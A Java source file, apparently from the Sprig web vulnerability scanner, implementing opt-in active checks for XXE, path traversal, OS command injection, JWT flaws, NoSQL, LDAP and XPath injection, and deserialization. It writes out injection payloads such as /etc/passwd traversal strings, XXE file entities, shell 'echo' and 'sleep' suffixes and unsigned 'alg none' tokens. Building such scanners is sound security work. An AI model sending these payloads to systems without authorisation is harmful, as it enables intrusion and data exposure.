package com.ccs.sprig.core.scanner;

import com.ccs.sprig.core.jwt.Jwt;
import com.ccs.sprig.core.jwt.JwtSecrets;
import com.ccs.sprig.core.model.Exchange;
import com.google.gson.JsonObject;
import com.google.gson.JsonPrimitive;
import java.io.IOException;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.EnumSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * Opt-in active checks beyond the low-impact default set. Every finding needs a probe/control differential
 * and, where practical, a fresh-marker retest. Intrusive families (file reads, command execution and
 * intrusive out-of-band payloads) run only when the scan explicitly allows intrusive checks.
 */
final class ExtendedChecks {
    private ExtendedChecks() { }

    static final Pattern TEMPLATE_ERROR = Pattern.compile("(?i)(jinja2\\.exceptions\\.|TemplateSyntaxError|Twig[_\\\\]Error|freemarker\\.core\\.|FreeMarker template error|org\\.apache\\.velocity\\.|ParseErrorException|Smarty(?:Compiler)?Exception|Liquid syntax error|org\\.thymeleaf\\.|TemplateInputException|mako\\.exceptions|django\\.template\\.|com\\.mitchellbosecke\\.pebble|PebbleException|nunjucks|Template render error|Handlebars.*Parse error|ERB::|tornado\\.template)");
    static final Pattern NOSQL_ERROR = Pattern.compile("(?i)(MongoError|MongoServerError|MongoParseError|BSONTypeError|BSONError|MongoDB\\.Driver|com\\.mongodb\\.|CastError: Cast to|unknown operator: \\$|SyntaxError: unterminated string literal.*\\$where|CouchDB.*error)");
    static final Pattern XPATH_ERROR = Pattern.compile("(?i)(XPathException|javax\\.xml\\.xpath|System\\.Xml\\.XPath|xmlXPathEval|XPathEvalError|SimpleXMLElement::xpath|Invalid predicate|XPath syntax error|DOMXPath::(?:query|evaluate)|lxml\\.etree\\.XPath|Expression must evaluate to a node-set)");
    static final Pattern LDAP_ERROR = Pattern.compile("(?i)(javax\\.naming\\.(?:directory|NameNotFoundException|InvalidNameException)|com\\.sun\\.jndi\\.ldap|LDAPException|Bad search filter|ldap_search\\(|ldap_(?:list|read)\\(\\)|Invalid DN syntax|IPWorksASP\\.LDAP|Products\\.LDAPMultiPlugins|System\\.DirectoryServices|Novell\\.Directory\\.Ldap)");
    static final Pattern DESERIALIZE_ERROR = Pattern.compile("(?i)(java\\.io\\.(?:StreamCorruptedException|EOFException|InvalidClassException|OptionalDataException)|ObjectInputStream|unserialize\\(\\)|_pickle\\.UnpicklingError|pickle\\.UnpicklingError|marshal data too short|incompatible marshal file format|System\\.Runtime\\.Serialization|BinaryFormatter|SerializationException)");
    static final Pattern PASSWD = Pattern.compile("root:[^:\\r\\n]{0,40}:0:0:");
    static final Pattern WIN_INI = Pattern.compile("(?i)(\\[fonts\\]|; for 16-bit app support|\\[extensions\\])");
    static final Pattern GRAPHQL_PATH = Pattern.compile("(?i).*/(?:graphql|graphiql|gql|graph)(?:/|$).*");

    static void passive(ScanRequest request, Exchange baseline, String body, List<CustomCheck> custom, Set<String> enabled, List<Finding> out) {
        if (enabled.contains("deserialization")) for (String[] hit : serialized(request)) {
            out.add(ScanSupport.finding("serialized-object-observation", "Info", "Observation", "Serialized " + hit[1] + " object in request",
                    "A value in the request looks like a serialized " + hit[1] + " object. If the server deserializes it without integrity protection, crafted objects may lead to code execution. This observation does not show that the value is deserialized; nothing was sent.",
                    request, hit[0], "Signature: " + hit[2] + "; value omitted", baseline));
        }
        for (CustomCheck check : custom) {
            if (check.active || !enabled.contains(check.scanId())) continue;
            boolean matched;
            try { matched = check.pattern("").matcher(CustomCheck.text(check.location, request, baseline, body)).find(); }
            catch (RuntimeException invalid) { continue; }
            if (matched != check.negate) out.add(ScanSupport.finding(check.scanId(), check.severity, check.confidence, check.title,
                    (check.description.isEmpty() ? "Custom passive check matched." : check.description) + " (custom check " + check.id + ")", request, "", "Custom expression " + (check.negate ? "absent" : "matched") + " in " + check.location.name().toLowerCase(Locale.ROOT).replace('_', ' '), baseline));
        }
    }

    static void run(ScanRequest request, Exchange baseline, String body, List<ScanRequest.Point> points, Set<String> enabled, boolean intrusive,
                    OobTracker oob, List<CustomCheck> custom, ActiveChecks.Sender sender, List<Finding> out) throws IOException {
        if (!complete(baseline)) return;
        if (enabled.contains("graphql")) graphql(request, baseline, sender, out);
        if (enabled.contains("jwt")) jwt(request, baseline, sender, out);
        if (request.method.equals("POST") && request.xmlBody()) {
            if (enabled.contains("xxe")) xxeExpansion(request, baseline, sender, out);
            if (intrusive && enabled.contains("xxe-file")) xxeFile(request, baseline, body, sender, out);
            if (oob != null && enabled.contains("oob-interaction")) xxeOob(request, baseline, oob, sender);
        }
        if (oob != null && enabled.contains("oob-interaction")) headerOob(request, baseline, oob, sender);
        if (enabled.contains("deserialization")) deserializationErrors(request, baseline, body, sender, out);
        for (ScanRequest.Point point : points) {
            if (sender.cancelled()) break;
            if (enabled.contains("xss-context") && ScanSupport.html(baseline)) xssContext(point, baseline, sender, out);
            if (enabled.contains("template-error")) errorDifferential("template-error", "template-error-signature", "Template engine error after malformed syntax",
                    "Malformed template syntax produced a template-engine error that a benign control did not. User input may reach a template compiler; evaluation was not attempted.",
                    point, baseline, body, new String[]{"${{<%[%'\"}}%\\.", "{{sprig", "<%= sprig"}, TEMPLATE_ERROR, sender, out);
            if (enabled.contains("nosql")) { nosqlOperator(point, baseline, sender, out); errorDifferential("nosql", "nosql-error-signature", "NoSQL database error after quote input",
                    "A NoSQL/MongoDB error signature appeared after quote and operator characters and was absent from a benign control. This is a lead; no data was read or changed.",
                    point, baseline, body, new String[]{"'\"\\", "{\"$sprig\":1}"}, NOSQL_ERROR, sender, out); }
            if (enabled.contains("xpath")) errorDifferential("xpath", "xpath-error-signature", "XPath error after quote input",
                    "An XPath processor error appeared after a quote and was absent from a benign control. User input may be concatenated into an XPath expression.",
                    point, baseline, body, new String[]{"'", "\"", "']"}, XPATH_ERROR, sender, out);
            if (enabled.contains("ldap")) errorDifferential("ldap", "ldap-error-signature", "LDAP error after filter metacharacters",
                    "An LDAP library error appeared after filter metacharacters and was absent from a benign control. User input may be concatenated into an LDAP filter.",
                    point, baseline, body, new String[]{"*)(|(objectClass=*", ")(", "\\"}, LDAP_ERROR, sender, out);
            if (intrusive && enabled.contains("path-traversal")) pathTraversal(point, baseline, body, sender, out);
            if (intrusive && enabled.contains("os-command")) osCommand(point, baseline, sender, out);
            if (oob != null && enabled.contains("oob-interaction")) urlOob(point, baseline, oob, sender);
            if (oob != null && intrusive && enabled.contains("oob-intrusive")) intrusiveOob(point, baseline, oob, sender);
            for (CustomCheck check : custom) {
                if (!check.active || !enabled.contains(check.scanId()) || (check.intrusive && !intrusive)) continue;
                if (check.usesOob() && oob == null) continue;
                customActive(check, point, baseline, body, oob, sender, out);
            }
        }
    }

    // ---------------------------------------------------------------- generic error differential

    private static void errorDifferential(String check, String findingId, String title, String detail, ScanRequest.Point point, Exchange baseline, String baselineBody,
                                          String[] payloads, Pattern signature, ActiveChecks.Sender sender, List<Finding> out) throws IOException {
        if (signature.matcher(baselineBody).find()) return;
        for (String payload : payloads) {
            if (sender.cancelled()) return;
            Exchange probe = sender.send(check, point.mutate(point.value + payload));
            if (!complete(probe)) continue;
            String text = ScanSupport.text(probe);
            Matcher match = signature.matcher(text);
            if (!match.find()) continue;
            String found = match.group().toLowerCase(Locale.ROOT), evidence = ScanSupport.snippet(text, match.start());
            Exchange control = sender.send(check, point.mutate(point.value + "sprig" + ScanSupport.token()));
            Exchange retest = sender.send(check, point.mutate(point.value + payload));
            if (!complete(control) || signature.matcher(ScanSupport.text(control)).find() || !complete(retest)) return;
            Matcher again = signature.matcher(ScanSupport.text(retest));
            if (!again.find() || !found.equals(again.group().toLowerCase(Locale.ROOT))) return;
            out.add(ScanSupport.finding(findingId, "Medium", "Tentative", title, detail, point.base, point.label(),
                    "Payload suffix: " + ScanSupport.trim(payload, 80) + "; signature: " + ScanSupport.trim(match.group(), 120) + "; context: " + evidence, baseline, probe, control, retest));
            return;
        }
    }

    // ---------------------------------------------------------------- XSS breakout characters

    private static void xssContext(ScanRequest.Point point, Exchange baseline, ActiveChecks.Sender sender, List<Finding> out) throws IOException {
        String[] first = breakout(point, sender);
        if (first == null) return;
        String[] second = breakout(point, sender);
        if (second == null || !first[0].equals(second[0]) || !first[1].equals(second[1])) return;
        out.add(ScanSupport.finding("reflected-xss-breakout", "High", "Firm", "Reflected input can break out of its HTML context",
                "Two fresh markers were reflected with the characters needed to leave their context unencoded (" + first[1] + "). Context: " + first[0] + ". Script execution was not attempted; confirm in a browser, for example with the DOM monitor in Sprig's browser.",
                point.base, point.label(), "Context: " + first[0] + "; unencoded: " + first[1] + "; sample: " + first[2], baseline));
    }

    /** Returns {context, survivingCharacters, snippet} when the reflection allows a breakout, otherwise null. */
    private static String[] breakout(ScanRequest.Point point, ActiveChecks.Sender sender) throws IOException {
        String t = ScanSupport.token(), a = "sprig" + t + "a", b = "sprig" + t + "b";
        Exchange probe = sender.send("xss-context", point.mutate(a + "<>\"'`" + b));
        if (!success(probe) || !ScanSupport.html(probe)) return null;
        String body = ScanSupport.text(probe);
        int i = body.indexOf(a);
        if (i < 0) return null;
        int j = body.indexOf(b, i);
        if (j < 0 || j - i > 200) return null;
        String between = body.substring(i + a.length(), j);
        StringBuilder survived = new StringBuilder();
        for (char c : "<>\"'`".toCharArray()) if (between.indexOf(c) >= 0) survived.append(c);
        String context = new HtmlModel(body).context(i, a);
        char before = i > 0 ? body.charAt(i - 1) : ' ';
        String s = survived.toString();
        boolean breakout;
        if (context.startsWith("JavaScript")) breakout = (before == '\'' || before == '"' || before == '`') ? s.indexOf(before) >= 0 : s.indexOf('<') >= 0 || s.indexOf('\'') >= 0 || s.indexOf('"') >= 0;
        else if (context.startsWith("event-handler")) breakout = s.indexOf('\'') >= 0 || s.indexOf('"') >= 0;
        else if (context.startsWith("HTML attribute")) breakout = (before == '"' || before == '\'') ? s.indexOf(before) >= 0 : s.indexOf('>') >= 0;
        else if (context.equals("HTML tag")) breakout = s.indexOf('>') >= 0;
        else breakout = s.indexOf('<') >= 0 && s.indexOf('>') >= 0;
        if (!breakout) return null;
        return new String[]{context, s, ScanSupport.snippet(body, i)};
    }

    // ---------------------------------------------------------------- NoSQL operators

    private static void nosqlOperator(ScanRequest.Point point, Exchange baseline, ActiveChecks.Sender sender, List<Finding> out) throws IOException {
        if (point.type != ScanConfig.InsertionType.QUERY && point.type != ScanConfig.InsertionType.FORM && point.type != ScanConfig.InsertionType.JSON) return;
        String random = "sprig" + ScanSupport.token();
        ScanRequest plain = point.mutate(random), ne, control;
        if (point.type == ScanConfig.InsertionType.JSON) {
            JsonObject op = new JsonObject(); op.add("$ne", new JsonPrimitive(random));
            JsonObject nested = new JsonObject(); nested.add("sprig", new JsonPrimitive(random));
            ne = point.mutateJson(op); control = point.mutateJson(nested);
        } else {
            ne = point.mutateRenamed(point.name + "[$ne]", random);
            control = point.mutateRenamed(point.name + "[sprig]", random);
        }
        Exchange p1 = sender.send("nosql", plain), n1 = sender.send("nosql", ne), c1 = sender.send("nosql", control), p2 = sender.send("nosql", plain), n2 = sender.send("nosql", ne);
        if (!complete(p1) || !complete(n1) || !complete(c1) || !complete(p2) || !complete(n2)) return;
        String plainText = ScanSupport.text(p1), neText = ScanSupport.text(n1);
        if (!plainText.equals(ScanSupport.text(p2)) || !neText.equals(ScanSupport.text(n2)) || p1.status != p2.status || n1.status != n2.status) return;
        if (!plainText.equals(ScanSupport.text(c1)) || c1.status != p1.status) return;
        if (neText.equals(plainText) || (n1.status == p1.status && Math.abs(neText.length() - plainText.length()) < 20)) return;
        out.add(ScanSupport.finding("nosql-operator-differential", "Medium", "Tentative", "Query operator changed the response",
                "A not-equal operator for a random value produced a stable response different from the plain random value, while a nested non-operator object behaved like the plain value. The parameter may reach a MongoDB-style query. No data was changed.",
                point.base, point.label(), "Statuses plain/operator/control: " + p1.status + "/" + n1.status + "/" + c1.status + "; lengths " + plainText.length() + "/" + neText.length(), baseline, n1, p1, c1, p2, n2));
    }

    // ---------------------------------------------------------------- XML entities

    private static String rootName(String xml) {
        int p = 0;
        while ((p = xml.indexOf('<', p)) >= 0) {
            if (p + 1 < xml.length() && (xml.charAt(p + 1) == '?' || xml.charAt(p + 1) == '!')) { p++; continue; }
            int n = p + 1;
            while (n < xml.length() && (Character.isLetterOrDigit(xml.charAt(n)) || ":-_.".indexOf(xml.charAt(n)) >= 0)) n++;
            return n > p + 1 ? xml.substring(p + 1, n) : null;
        }
        return null;
    }

    /** Inserts an internal DTD subset after the XML declaration; null when the document already has a DTD. */
    static String withDoctype(String xml, String subset) {
        if (xml.contains("<!DOCTYPE") || xml.contains("<!doctype")) return null;
        String root = rootName(xml);
        if (root == null) return null;
        int insert = 0;
        if (xml.trim().startsWith("<?xml")) { int end = xml.indexOf("?>"); if (end < 0) return null; insert = end + 2; }
        return xml.substring(0, insert) + "<!DOCTYPE " + root + " [" + subset + "]>" + xml.substring(insert);
    }

    private static List<ScanRequest.Point> xmlPoints(ScanRequest request) throws IOException {
        return request.points(EnumSet.of(ScanConfig.InsertionType.XML), java.util.Collections.emptySet(), 3);
    }

    private static String replaced(ScanRequest.Point point, String raw) {
        String text = new String(point.base.body, StandardCharsets.UTF_8);
        return text.substring(0, point.index) + raw + text.substring(point.end);
    }

    private static void xxeExpansion(ScanRequest request, Exchange baseline, ActiveChecks.Sender sender, List<Finding> out) throws IOException {
        for (ScanRequest.Point point : xmlPoints(request)) {
            if (sender.cancelled()) return;
            String t1 = ScanSupport.token(), t2 = ScanSupport.token(), expected = "sprig" + t1 + t2;
            String doc = withDoctype(replaced(point, "&spra;&sprb;"), "<!ENTITY spra \"sprig" + t1 + "\"><!ENTITY sprb \"" + t2 + "\">");
            if (doc == null) return;
            Exchange probe = sender.send("xxe", request.withBody(doc.getBytes(StandardCharsets.UTF_8)));
            if (!complete(probe) || !ScanSupport.text(probe).contains(expected)) continue;
            String u1 = ScanSupport.token(), u2 = ScanSupport.token();
            String again = withDoctype(replaced(point, "&spra;&sprb;"), "<!ENTITY spra \"sprig" + u1 + "\"><!ENTITY sprb \"" + u2 + "\">");
            Exchange retest = sender.send("xxe", request.withBody(again.getBytes(StandardCharsets.UTF_8)));
            if (!complete(retest) || !ScanSupport.text(retest).contains("sprig" + u1 + u2)) return;
            out.add(ScanSupport.finding("xml-entity-expansion", "Medium", "Firm", "XML parser expands document-defined entities",
                    "Two internal entities declared in an inline DTD were expanded and their concatenation was reflected. The parser processes DTDs, a precondition for XXE. No external resource was requested by this check.",
                    request, point.label(), "Expanded marker " + expected + " reflected; retest matched", baseline, probe, retest));
            return;
        }
    }

    private static void xxeFile(ScanRequest request, Exchange baseline, String baselineBody, ActiveChecks.Sender sender, List<Finding> out) throws IOException {
        if (PASSWD.matcher(baselineBody).find() || WIN_INI.matcher(baselineBody).find()) return;
        for (ScanRequest.Point point : xmlPoints(request)) {
            for (String[] target : new String[][]{{"file:///etc/passwd", "unix"}, {"file:///c:/windows/win.ini", "windows"}}) {
                if (sender.cancelled()) return;
                String doc = withDoctype(replaced(point, "&sprf;"), "<!ENTITY sprf SYSTEM \"" + target[0] + "\">");
                if (doc == null) return;
                Exchange probe = sender.send("xxe-file", request.withBody(doc.getBytes(StandardCharsets.UTF_8)));
                if (!complete(probe)) continue;
                Pattern signature = target[1].equals("unix") ? PASSWD : WIN_INI;
                Matcher m = signature.matcher(ScanSupport.text(probe));
                if (!m.find()) continue;
                Exchange retest = sender.send("xxe-file", request.withBody(doc.getBytes(StandardCharsets.UTF_8)));
                if (!complete(retest) || !signature.matcher(ScanSupport.text(retest)).find()) return;
                out.add(ScanSupport.finding("xxe-file-read", "High", "Firm", "XML external entity read a local file",
                        "An external entity pointing at " + target[0] + " returned that file's recognizable content twice. File content beyond the signature is omitted from this report.",
                        request, point.label(), "Signature of " + target[0] + " present; retest matched", baseline, probe, retest));
                return;
            }
        }
    }

    private static void xxeOob(ScanRequest request, Exchange baseline, OobTracker oob, ActiveChecks.Sender sender) throws IOException {
        String text = new String(request.body, StandardCharsets.UTF_8), marker = oob.marker(), url = "http://" + oob.host(marker) + "/sprig/" + marker;
        String doc = withDoctype(text, "<!ENTITY % sprp SYSTEM \"" + url + "\"> %sprp;");
        if (doc == null) return;
        if (!oob.register(marker, new OobTracker.Sent("xxe", "oob-xxe", "Out-of-band XML external entity", "High",
                "An XML parameter entity pointing at your Collaborator was fetched, so the parser resolves external entities.", request, "xml:DOCTYPE", url))) return;
        Exchange probe = sender.send("oob-interaction", request.withBody(doc.getBytes(StandardCharsets.UTF_8)));
        oob.sentWith(marker, baseline, probe);
    }

    // ---------------------------------------------------------------- serialized objects

    /** {pointLabel, type, signature} for each serialized-looking value; never includes the value itself. */
    static List<String[]> serialized(ScanRequest request) {
        List<String[]> out = new ArrayList<>();
        List<ScanRequest.Point> points;
        try { points = request.points(EnumSet.allOf(ScanConfig.InsertionType.class), java.util.Collections.emptySet(), 24); }
        catch (IOException invalid) { points = new ArrayList<>(); }
        java.util.Set<String> labels = new java.util.HashSet<>();
        for (ScanRequest.Point point : points) {
            String[] type = serializedType(point.value);
            if (type != null && out.size() < 8 && labels.add(point.label())) out.add(new String[]{point.label(), type[0], type[1]});
        }
        // Session cookies and credential headers are not insertion points, but serialized state often lives there.
        for (String[] header : request.headers) {
            if (out.size() >= 8) break;
            if (header[0].equalsIgnoreCase("Cookie")) {
                for (String pair : header[1].split(";")) {
                    int eq = pair.indexOf('=');
                    if (eq <= 0) continue;
                    String name = pair.substring(0, eq).trim(), label = "cookie:" + name;
                    String[] type = serializedType(ScanSupport.decode(pair.substring(eq + 1).trim()));
                    if (type != null && out.size() < 8 && labels.add(label)) out.add(new String[]{label, type[0], type[1]});
                }
            } else {
                String[] type = serializedType(header[1]);
                String label = "header:" + header[0];
                if (type != null && labels.add(label)) out.add(new String[]{label, type[0], type[1]});
            }
        }
        if (out.isEmpty() && request.body.length > 0) {
            String[] type = serializedType(new String(request.body, StandardCharsets.ISO_8859_1));
            if (type != null) out.add(new String[]{"body", type[0], type[1]});
        }
        return out;
    }

    static String[] serializedType(String value) {
        if (value == null || value.length() < 8) return null;
        String v = value.trim();
        if (v.startsWith("rO0AB")) return new String[]{"Java", "Base64 rO0AB (AC ED 00 05)"};
        if (v.regionMatches(true, 0, "aced0005", 0, 8)) return new String[]{"Java", "hex ACED0005"};
        if (v.length() >= 2 && (v.charAt(0) & 0xff) == 0xac && (v.charAt(1) & 0xff) == 0xed) return new String[]{"Java", "raw AC ED"};
        if (v.startsWith("AAEAAAD/////")) return new String[]{".NET BinaryFormatter", "Base64 AAEAAAD/////"};
        if (v.matches("(?s)(?:O:\\d{1,4}:\"[A-Za-z_\\\\][\\w\\\\]{0,200}\":\\d{1,4}:\\{|a:\\d{1,4}:\\{).*")) return new String[]{"PHP", "O:/a: serialize() prefix"};
        if (v.startsWith("gASV") || v.startsWith("gANj") || v.startsWith("gAJ")) return new String[]{"Python pickle", "Base64 pickle protocol header"};
        if (v.startsWith("BAh")) return new String[]{"Ruby Marshal", "Base64 04 08 header"};
        if (v.contains("!!python/object") || v.contains("!ruby/object")) return new String[]{"YAML object", "language-specific YAML tag"};
        try {
            if (v.matches("[A-Za-z0-9+/=_-]{12,}")) {
                byte[] decoded = Base64.getDecoder().decode(v.replace('-', '+').replace('_', '/'));
                String text = new String(decoded, StandardCharsets.ISO_8859_1);
                if (text.matches("(?s)(?:O:\\d{1,4}:\"[A-Za-z_\\\\][\\w\\\\]{0,200}\":\\d{1,4}:\\{|a:\\d{1,4}:\\{).*")) return new String[]{"PHP", "Base64-encoded serialize() prefix"};
            }
        } catch (IllegalArgumentException notBase64) { /* not encoded */ }
        return null;
    }

    private static void deserializationErrors(ScanRequest request, Exchange baseline, String baselineBody, ActiveChecks.Sender sender, List<Finding> out) throws IOException {
        if (DESERIALIZE_ERROR.matcher(baselineBody).find()) return;
        List<ScanRequest.Point> points = request.points(EnumSet.allOf(ScanConfig.InsertionType.class), java.util.Collections.emptySet(), 24);
        int tested = 0;
        for (ScanRequest.Point point : points) {
            String[] type = serializedType(point.value);
            if (type == null || point.value.length() < 16 || tested++ >= 4 || sender.cancelled()) continue;
            String truncated = point.value.substring(0, point.value.length() / 2);
            Exchange probe = sender.send("deserialization", point.mutate(truncated));
            if (!complete(probe)) continue;
            Matcher m = DESERIALIZE_ERROR.matcher(ScanSupport.text(probe));
            if (!m.find()) continue;
            Exchange retest = sender.send("deserialization", point.mutate(point.value.substring(0, point.value.length() / 2 + 1)));
            if (!complete(retest) || !DESERIALIZE_ERROR.matcher(ScanSupport.text(retest)).find()) continue;
            out.add(ScanSupport.finding("deserialization-error", "Medium", "Firm", "Server deserializes a client-supplied " + type[0] + " object",
                    "Truncated copies of a serialized value produced deserializer errors absent from the baseline. Untrusted deserialization can enable code execution with suitable classes; no gadget payload was sent.",
                    point.base, point.label(), "Error: " + ScanSupport.trim(m.group(), 120) + "; second truncation reproduced it", baseline, probe, retest));
        }
    }

    // ---------------------------------------------------------------- JWT

    private static void jwt(ScanRequest request, Exchange baseline, ActiveChecks.Sender sender, List<Finding> out) throws IOException {
        String header = null, token = null;
        for (String[] h : request.headers) { String found = Jwt.find(h[1]); if (found != null) { header = h[0]; token = found; break; } }
        if (token == null) return;
        Jwt parsed;
        try { parsed = Jwt.parse(token); } catch (IllegalArgumentException invalid) { return; }
        String alg = parsed.algorithm(), location = "header:" + header;
        if (alg.toUpperCase(Locale.ROOT).startsWith("HS")) {
            try {
                String secret = Jwt.findHmacSecret(token, JwtSecrets.COMMON);
                if (secret != null) out.add(ScanSupport.finding("jwt-weak-secret", "High", "Certain", "JWT signed with a guessable HMAC secret",
                        "The token's " + alg + " signature verifies with a secret from Sprig's built-in list of common secrets. Anyone can forge tokens. This was checked offline; no request was sent.",
                        request, location, "Secret: " + secret + " (length " + secret.length() + ")", baseline));
            } catch (java.security.GeneralSecurityException ignored) { /* unsupported algorithm */ }
        }
        if (!success(baseline)) return;
        String baseText = ScanSupport.text(baseline);
        Exchange garbage = sender.send("jwt", request.header(header, request.header(header).replace(token, "sprig.invalid.token")));
        if (!complete(garbage) || (garbage.status == baseline.status && similar(ScanSupport.text(garbage), baseText))) return;
        byte[] random = new byte[Math.max(16, parsed.signature.length)];
        new java.security.SecureRandom().nextBytes(random);
        String badSignature = parsed.signingInput + "." + Base64.getUrlEncoder().withoutPadding().encodeToString(random);
        Exchange tampered = sender.send("jwt", request.header(header, request.header(header).replace(token, badSignature)));
        if (complete(tampered) && tampered.status == baseline.status && similar(ScanSupport.text(tampered), baseText)) {
            out.add(ScanSupport.finding("jwt-signature-not-verified", "High", "Firm", "JWT accepted with an invalid signature",
                    "A copy of the token with random signature bytes produced the same response as the original, while a malformed token did not. The server may not verify signatures.",
                    request, location, "Statuses original/invalid-signature/garbage: " + baseline.status + "/" + tampered.status + "/" + garbage.status, baseline, tampered, garbage));
            return;
        }
        for (String none : new String[]{"none", "None", "NONE"}) {
            if (sender.cancelled()) return;
            String unsigned = Jwt.unsigned(Jwt.withAlgorithm(parsed.header, none), parsed.payload);
            Exchange probe = sender.send("jwt", request.header(header, request.header(header).replace(token, unsigned)));
            if (complete(probe) && probe.status == baseline.status && similar(ScanSupport.text(probe), baseText)) {
                out.add(ScanSupport.finding("jwt-alg-none-accepted", "High", "Firm", "Unsigned JWT accepted (alg " + none + ")",
                        "An unsigned copy of the token with alg \"" + none + "\" produced the same response as the original, while a malformed token did not. Forged claims may be accepted.",
                        request, location, "Statuses original/unsigned/garbage: " + baseline.status + "/" + probe.status + "/" + garbage.status, baseline, probe, garbage));
                return;
            }
        }
    }

    private static boolean similar(String a, String b) {
        if (a.equals(b)) return true;
        int max = Math.max(a.length(), b.length());
        return max > 0 && Math.abs(a.length() - b.length()) <= Math.max(16, max / 50);
    }

    // ---------------------------------------------------------------- GraphQL

    private static void graphql(ScanRequest request, Exchange baseline, ActiveChecks.Sender sender, List<Finding> out) throws IOException {
        if (!GRAPHQL_PATH.matcher(request.uri.getRawPath() == null ? "" : request.uri.getRawPath()).matches()) return;
        String query = URLEncoder.encode("query{__schema{queryType{name}}}", "UTF-8");
        java.net.URI uri = ScanSupport.canonical(request.uri.getScheme() + "://" + request.uri.getRawAuthority() + request.uri.getRawPath() + "?query=" + query);
        ScanRequest probeRequest = new ScanRequest(uri, "GET", request.method("GET", false).headers, new byte[0]).header("Accept", "application/json");
        Exchange probe = sender.send("graphql", probeRequest);
        if (!complete(probe)) return;
        String text = ScanSupport.text(probe);
        if (!text.contains("\"__schema\"") || !text.contains("\"queryType\"")) return;
        out.add(ScanSupport.finding("graphql-introspection", "Low", "Certain", "GraphQL introspection is enabled",
                "A read-only introspection query returned schema data. Introspection exposes the full API surface; disable it in production unless it is intended.",
                probeRequest, "query:query", "Response contains __schema.queryType", baseline, probe));
    }

    // ---------------------------------------------------------------- intrusive: file read and commands

    private static void pathTraversal(ScanRequest.Point point, Exchange baseline, String baselineBody, ActiveChecks.Sender sender, List<Finding> out) throws IOException {
        if (PASSWD.matcher(baselineBody).find() || WIN_INI.matcher(baselineBody).find()) return;
        List<String[]> payloads = new ArrayList<>();
        String up = "../../../../../../../../";
        payloads.add(new String[]{up + "etc/passwd", "unix"});
        payloads.add(new String[]{"....//....//....//....//....//....//....//etc/passwd", "unix"});
        payloads.add(new String[]{"/etc/passwd", "unix"});
        int slash = point.value.lastIndexOf('/');
        if (slash > 0) payloads.add(new String[]{point.value.substring(0, slash + 1) + up + "etc/passwd", "unix"});
        payloads.add(new String[]{up + "etc/passwd\u0000.png", "unix"});
        payloads.add(new String[]{"..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", "unix"});
        payloads.add(new String[]{"..\\..\\..\\..\\..\\..\\..\\windows\\win.ini", "windows"});
        for (String[] payload : payloads) {
            if (sender.cancelled()) return;
            Exchange probe = sender.send("path-traversal", point.mutate(payload[0]));
            if (!complete(probe)) continue;
            Pattern signature = payload[1].equals("unix") ? PASSWD : WIN_INI;
            if (!signature.matcher(ScanSupport.text(probe)).find()) continue;
            Exchange control = sender.send("path-traversal", point.mutate(up + "etc/sprig" + ScanSupport.token()));
            Exchange retest = sender.send("path-traversal", point.mutate(payload[0]));
            if (!complete(retest) || !signature.matcher(ScanSupport.text(retest)).find() || (complete(control) && signature.matcher(ScanSupport.text(control)).find())) return;
            out.add(ScanSupport.finding("path-traversal-file-read", "High", "Firm", "Path traversal read a system file",
                    "The payload returned recognizable content of a well-known system file twice, while a request for a nonexistent file did not. File content is omitted from this report.",
                    point.base, point.label(), "Payload: " + ScanSupport.trim(payload[0].replace("\u0000", "%00"), 120) + "; " + (payload[1].equals("unix") ? "/etc/passwd" : "win.ini") + " signature present", baseline, probe, control, retest));
            return;
        }
    }

    private static void osCommand(ScanRequest.Point point, Exchange baseline, ActiveChecks.Sender sender, List<Finding> out) throws IOException {
        String[][] forms = {
                {";echo spr''ig%s;", "sh"}, {"|echo spr''ig%s", "sh"}, {"$(echo spr''ig%s)", "sh"}, {"`echo spr''ig%s`", "sh"},
                {"&&echo spr''ig%s", "sh"}, {"\necho spr''ig%s\n", "sh"}, {"';echo spr\"\"ig%s;'", "sh"}, {"\";echo spr''ig%s;\"", "sh"},
                {"&echo spr^ig%s&", "cmd"}, {"|echo spr^ig%s", "cmd"}};
        for (String[] form : forms) {
            if (sender.cancelled()) return;
            String token = ScanSupport.token(), expected = "sprig" + token;
            Exchange probe = sender.send("os-command", point.mutate(point.value + String.format(Locale.ROOT, form[0], token)));
            if (!complete(probe) || !ScanSupport.text(probe).contains(expected)) continue;
            String other = ScanSupport.token();
            Exchange retest = sender.send("os-command", point.mutate(point.value + String.format(Locale.ROOT, form[0], other)));
            if (!complete(retest) || !ScanSupport.text(retest).contains("sprig" + other)) return;
            out.add(ScanSupport.finding("os-command-output", "High", "Firm", "OS command output returned",
                    "Shell syntax that only produces the joined marker when a " + form[1] + " shell runs echo returned that marker twice with fresh values. The application likely passes input to a command shell.",
                    point.base, point.label(), "Template: " + ScanSupport.trim(form[0].replace("\n", "\\n"), 60) + "; output marker present", baseline, probe, retest));
            return;
        }
        timedCommand(point, baseline, sender, out);
    }

    private static void timedCommand(ScanRequest.Point point, Exchange baseline, ActiveChecks.Sender sender, List<Finding> out) throws IOException {
        String[][] forms = {{";sleep %d;", "sh"}, {"|sleep %d", "sh"}, {"$(sleep %d)", "sh"}, {"`sleep %d`", "sh"}, {"&&sleep %d", "sh"}, {"&ping -n %d 127.0.0.1&", "cmd"}};
        Exchange again = sender.send("os-command", point.base);
        if (!complete(again)) return;
        long base = Math.max(baseline.durationMillis, again.durationMillis);
        if (base > 8000) return;
        for (String[] form : forms) {
            if (sender.cancelled()) return;
            int delay = form[1].equals("cmd") ? 7 : 6;
            Exchange slow = sender.send("os-command", point.mutate(point.value + String.format(Locale.ROOT, form[0], delay)));
            if (slow == null || slow.durationMillis < base + 5000) continue;
            Exchange fast = sender.send("os-command", point.mutate(point.value + String.format(Locale.ROOT, form[0], form[1].equals("cmd") ? 1 : 0)));
            Exchange slowAgain = sender.send("os-command", point.mutate(point.value + String.format(Locale.ROOT, form[0], delay)));
            if (fast == null || slowAgain == null || fast.durationMillis > base + 2500 || slowAgain.durationMillis < base + 5000) return;
            out.add(ScanSupport.finding("os-command-delay", "High", "Firm", "OS command injection (time delay)",
                    "A sleep/ping command suffix delayed the response twice by about the requested time, while the same suffix with no delay returned promptly. Timing can be affected by load; retest to confirm.",
                    point.base, point.label(), "Durations baseline/no-delay/delay/delay: " + base + "/" + fast.durationMillis + "/" + slow.durationMillis + "/" + slowAgain.durationMillis + " ms", baseline, slow, fast, slowAgain));
            return;
        }
    }

